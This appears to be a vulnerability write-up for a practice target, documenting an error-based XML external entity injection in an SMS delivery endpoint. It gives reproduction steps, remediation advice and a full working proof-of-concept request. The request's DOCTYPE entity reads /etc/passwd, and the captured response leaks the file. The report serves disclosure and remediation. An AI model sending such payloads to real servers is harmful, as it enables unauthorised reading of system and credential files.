## Title
CloudSMS - Error-Based XML External Entity (XXE) Injection and Local File Read in SXMP SMS Delivery (`<operatorId>`)

## Description
**Affected URL:** https://sms.pwnedbox.site/index.php

An Error-Based XML External Entity (XXE) injection vulnerability exists in the SXMP v1.0 (`text/xml`) SMS delivery endpoint (`POST /index.php`) on `sms.pwnedbox.site`. When sending an SMS message, the backend parses the `<operation type="deliver">` XML payload with external entity resolution enabled and validates that `<operatorId>` is an integer. When an attacker defines an external `SYSTEM` entity (`file:///etc/passwd`) and injects it into `<operatorId>`, the integer type validation fails and reflects the entire resolved file contents inside the `error code="1010"` XML error message (`Unable to convert [<file_contents>] to an integer for [operatorId]`).

## Steps to Reproduce
1. Log in to `https://sms.pwnedbox.site/index.php` (`Kevin Lee`, API Admin), navigate to **Send Message**, fill out the SMS fields, click **Send**, and intercept the `POST /index.php` `text/xml` request in Burp Suite.
2. Send the captured request to Burp Repeater and add a `DOCTYPE` declaration defining an external `SYSTEM` entity pointing to `file:///etc/passwd`, referencing `&payload;` inside the `<operatorId>` element.
3. Send the modified request and inspect the `HTTP/2 200 OK` `application/xml` response to view the full contents of `/etc/passwd` disclosed inside the `error code="1010"` message attribute.

## POC (Proof of Concept)
**Target Endpoint:** `https://sms.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: sms.pwnedbox.site
Cookie: PHPSESSID=56418eb50ccb2af05ce4ca0fd3eb0db2
Content-Type: text/xml
Content-Length: 513

<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<operation type="deliver">
  <account username="sxmp_user" password="key"/>
  <deliverRequest referenceId="REF1796601275151">
    <operatorId>&payload;</operatorId>
    <sourceAddress type="network">40404</sourceAddress>
    <destinationAddress type="international">+1555012345</destinationAddress>
    <text encoding="ISO-8859-1">Your verification code is 847291</text>
  </deliverRequest>
</operation>
```

**HTTP Response Snippet:**
```xml
<?xml version='1.0'?>
<operation type='deliver'>
  <error code='1010' message='Unable to convert [root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
] to an integer for [operatorId]'/>
</operation>
```

**Visual Evidence:**
- CloudSMS **Send SMS** portal (`sms.pwnedbox.site/index.php`) showing SXMP v1.0 (`XML/HTTP`) protocol info (`<operatorId> must be integer`, error code `1010 — Invalid type`).
  <img width="1850" height="838" alt="image" src="https://github.com/user-attachments/assets/2c893707-1beb-4ffd-ba2f-06f550ae1283" />

- Burp Suite Repeater sending `POST /index.php` with `file:///etc/passwd` injected into `<operatorId>` and returning the full contents of `/etc/passwd` inside the `<error code='1010' message='...'/>` response.
  <img width="1023" height="528" alt="image" src="https://github.com/user-attachments/assets/3c248e2a-9f08-47b7-afea-cce5ab42a8f7" />


## Impact
Because the XML parser resolves arbitrary external entities and verbose type-conversion errors reflect the resolved entity contents back to the caller:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, SMS gateway credentials, and environment configuration files.
- **Server-Side Request Forgery (SSRF):** Attackers can force the server to issue outbound HTTP/HTTPS requests to internal network services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs:** Configure the server-side XML parser to reject `DOCTYPE` declarations and disable external entity loading (e.g., setting `LIBXML_NONET` and disabling external entity resolution in PHP's `DOMDocument` / `SimpleXML` before parsing SXMP XML requests).
2. **Avoid Reflecting Raw Input in Error Messages:** Return generic validation error codes (`1010 — Invalid type for operatorId`) without echoing the raw or evaluated element value inside the XML error response.
